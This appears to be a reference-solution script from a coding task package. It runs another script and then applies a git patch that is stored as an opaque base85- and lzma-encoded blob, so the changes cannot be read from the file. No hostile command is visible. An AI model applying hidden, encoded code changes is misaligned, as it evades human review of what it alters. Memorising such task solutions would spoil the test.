#!/usr/bin/env bash
set -euo pipefail
script_dir=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)
bash "$script_dir/reference_careful.sh"
python3 - <<'PY' | git apply
import base64, lzma
payload = r"""{Wp48S^xk9=GL@E0stWa8~^|S5YJf5;0iwj8eIS~8c7Ml{1JUn-U?4g*(Al`(QrsV;7)0*)HOxv;8Xu2_C*CEN2jr#X6c-u(l7gZ0VttnC&>G*d^QCt{Z<Z(_RYqEPcpW-o4pV4y#%9Bi5Wzm4O8;ZaJ+DE9eRS9wiI$w3zY(D(2mk0n?~fzIVs{#B%~=(&TKM1*w_x(k_t7lY#F8bcw#5AjnczD^B(odnKE)J^JiGj<VaC!<)@?2Ey>OW73F8I2A}U>{yIyqY-*wg(_tWzMl@P(8{4po@$Mw>@iFCxz+3Yx?ksN(Ot0LB3nnmAVnh}OucF0rdSq8sa)q=V@6Wl!+8h}na+`owlH@T!zQ*f+M~-^=^I8f$flp2xgQG#7QDQ7-dSLBJpgIV~ZSsObW*J~k-H}_vl4|>3aF)MX&UEL^={9}?tx}bZ%7Pe=+snrfNiyZn@5NvJ*i_}}L1Cj}Ez|s^^!a!2&ZwAt#j+v9<cgAAk-58sD~KZ>7RQWlyQWIKROM5~qAsr!Jzz+6>iJpMrWVj$?HVbz!x<di<7lpH*l-7EuF8)wUGOm9>=ap0!4h;h2ER;VwbZ#E1+MS8bn;QxMFmqq=SZ`l^0^mjl=&vu|JjwqUVO;%avP=@)5t?*P(Pzt?n^Di-cjf`;KAD2RBmbY;iVbxx#+A|C6v<#tQFft&}kz7Y`Hebpr6)BK=3~1k+;8&zUwF^sVj~L1gcX^NQyz@OP?vNQ@w>@Mo2@`Sh$LSo06K$D?QB76^6zBZU~Wg^UNE#%blu(n>RR7{^5n`6{*Hvf)xMCBi3TB>T;?P1BDnt*}V$tzj9&ksT-PpupGI#p9)aliJ}>C`vPKa)4Sw{-#Qd2WvB1eAp=fRu4)Arq$*R1jNIiy?QfVbXHa9Ipf~ktypUa7S*sCg7B6Gcxi6W6K%Zv;@vy<d!};B=U)K4CvMO*=eZ?f{nDL4@>`v<kI%+H%kaB^$79#40axu*jkkU^HVHEL#>}DT_k?0|$Y3*CLc9!I~H8s13LD(Izk{{XaHL79%q^%Ac00000k}AqBuzL8&00FiJz!U%gzcl3SvBYQl0ssI200dcD"""
print(lzma.decompress(base64.b85decode(payload)).decode(), end="")
PY
